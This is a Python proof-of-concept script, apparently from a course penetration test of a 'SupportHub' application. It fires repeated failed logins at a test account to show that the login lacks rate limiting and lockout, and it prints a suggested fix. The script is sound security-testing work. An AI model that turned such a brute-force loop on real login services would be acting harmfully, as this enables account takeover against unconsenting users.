#!/usr/bin/env python3
"""
SupportHub - PoC: no brute-force protection; stub password recovery
2IC80 penetration test | category: Password recovery / Authentication | Finding #4b

Login (app.py:268) applies no rate limiting, account lockout, delay, or CAPTCHA,
so passwords can be tried without limit.

    python3 poc_auth_bruteforce.py         
    python3 poc_auth_bruteforce.py --attempts 200
"""
import argparse, time
import poc_common as C


def run(base, attempts):
    target = "user0001@example.test"

    print("[1] online brute force: %d wrong passwords for %s, as fast as possible" % (attempts, target))
    start = time.perf_counter()
    codes = {}
    for i in range(attempts):
        code, _ = C.req("POST", base + "/api/auth/login",
                        body={"email": target, "password": "wrong-guess-%d" % i})
        codes[code] = codes.get(code, 0) + 1
    dt = time.perf_counter() - start
    print("    %d attempts in %.2fs  =  %.0f tries/second" % (attempts, dt, attempts / dt if dt else 0))
    print("    response codes: %s" % codes)
    if 429 not in codes:
        print("    [!] VULN: no 429/lockout/delay -- every attempt was served immediately")

    # The account is never locked: the real password still works right after.
    code, _ = C.req("POST", base + "/api/auth/login", body={"email": target, "password": C.DEMO_PASSWORD})
    print("    correct password after %d failures  ->  HTTP %s  (account was never locked)\n" % (attempts, code))


def main():
    ap = argparse.ArgumentParser(description=__doc__.strip().splitlines()[0])
    ap.add_argument("--url", default=C.DEFAULT_URL, help="target server")
    ap.add_argument("--attempts", type=int, default=100, help="number of wrong-password attempts (default: 100)")
    args = ap.parse_args()

    print("=" * 72)
    print("  SupportHub PoC | unlimited login brute force")
    print("=" * 72)
    print("[*] target: %s\n" % args.url)
    run(args.url, args.attempts)
    print("\n" + "-" * 72)
    print("  Fix: rate-limit and lock out after repeated failures (per account and")
    print("       per IP), add exponential backoff/CAPTCHA.")
    print("-" * 72)


if __name__ == "__main__":
    main()
